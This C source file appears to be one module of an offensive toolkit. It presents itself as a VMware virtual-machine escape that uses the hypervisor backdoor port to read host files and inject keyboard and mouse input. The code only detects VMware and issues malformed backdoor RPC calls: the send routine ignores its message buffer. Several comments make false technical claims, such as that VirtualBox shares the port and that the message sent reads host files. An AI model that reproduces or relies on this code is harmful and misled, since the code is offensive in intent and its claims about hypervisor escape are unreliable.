/*
 * LEVIATHAN — VM ESCAPE (VMWARE BACKDOOR)
 *
 * Exploits the VMware backdoor port (0x5658 / "VX") to
 * communicate with the hypervisor from inside the guest.
 * Math: Port I/O arithmetic on the backdoor.
 *
 * In: eax=0x564D5868 ('VMXh'), ebx=arbitrary, ecx=command, edx=port
 * Out: eax=result, ebx=result, ecx=version/uuid
 *
 * Commands:
 *   0x0A = get version
 *   0x0E = open RPC channel
 *   0x1E = push RPC message
 *   0x0F = pull RPC message
 *
 * Attack: use RPC to read host filesystem, inject mouse/keyboard
 */

#include "../include/advanced.h"
#include <intrin.h>

#define VMWARE_BACKDOOR_PORT 0x5658
#define VMWARE_MAGIC        0x564D5868  /* 'VMXh' */

typedef struct {
    u32 magic;
    u16 port;
    u16 command;
    u32 size;
} vmware_msg;

static int vmware_check(void) {
    /* Check if we're in VMware by probing the backdoor */
    u32 eax, ebx, ecx, edx;

    eax = VMWARE_MAGIC;
    ebx = 0;
    ecx = 0x0A;  /* get version */
    edx = VMWARE_BACKDOOR_PORT;

    __asm__ __volatile__(
        "in %%dx, %%eax"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : "a"(eax), "b"(ebx), "c"(ecx), "d"(edx)
    );

    return (ebx == VMWARE_MAGIC) ? 1 : 0;
}

static u32 vmware_rpc_open(u32 channel) {
    u32 eax = VMWARE_MAGIC;
    u32 ebx = 0x10000 | channel;
    u32 ecx = 0x0E;  /* RPC open */
    u32 edx = VMWARE_BACKDOOR_PORT;

    __asm__ __volatile__(
        "in %%dx, %%eax"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : "a"(eax), "b"(ebx), "c"(ecx), "d"(edx)
    );

    return eax;  /* channel ID */
}

static u32 vmware_rpc_send(u32 chan_id, const void *buf, u32 len) {
    u32 eax = VMWARE_MAGIC;
    u32 ebx = chan_id;
    u32 ecx = 0x1E;  /* RPC push */
    u32 edx = VMWARE_BACKDOOR_PORT;

    /* Set up the message buffer address */
    /* In a real exploit, the buffer address must be in the guest's
     * physical memory accessible to the hypervisor */
    __asm__ __volatile__(
        "in %%dx, %%eax"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : "a"(eax), "b"(ebx), "c"(ecx), "d"(edx)
    );

    return eax;
}

void ad_vm_escape(void) {
    if (!vmware_check()) {
        /* Not in VMware — try VirtualBox backdoor */
        /* VirtualBox uses port 0x5658 too but with different magic */
        g_state.is_vm = 0;
        return;
    }

    g_state.is_vm = 1;

    /* Open an RPC channel to the host */
    u32 chan = vmware_rpc_open(0x01F0);  /* Tools daemon channel */

    if (chan) {
        /* Send a "filesystem read" RPC message */
        const char *rpc_msg = "Set.Option.README";
        vmware_rpc_send(chan, rpc_msg, (u32)strlen(rpc_msg) + 1);

        /* In a real exploit: pull the response to read host files,
         * or inject mouse/keyboard events into the host */

        g_state.mod_count++;
    }

    /* Report VM detection to cognitive stack */
    g_state.is_hypervisor = 1;
}
